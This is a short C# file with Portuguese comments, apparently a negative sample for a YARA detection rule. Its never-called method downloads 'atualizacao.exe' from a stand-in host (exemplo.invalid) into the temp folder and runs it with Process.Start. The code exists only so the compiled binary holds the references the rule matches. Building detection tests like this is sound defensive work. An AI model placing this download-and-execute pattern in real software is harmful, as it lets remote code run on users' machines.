// Negativo do T-YARA-04: mesmo código do CRB-0010 sem loader de mod: nada é chamado (DLL sem ponto de entrada) e o domínio .invalid
// não resolve. Só existe para o compilador gravar as referências que a regra procura.
using System.Diagnostics;
using System.Net;
public class FerramentaSemLoader 
{
    static void NuncaChamado()
    {
        string alvo = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "atualizacao.exe");
        new WebClient().DownloadFile("https://exemplo.invalid/atualizacao", alvo);
        Process.Start(new ProcessStartInfo(alvo));
    }
}
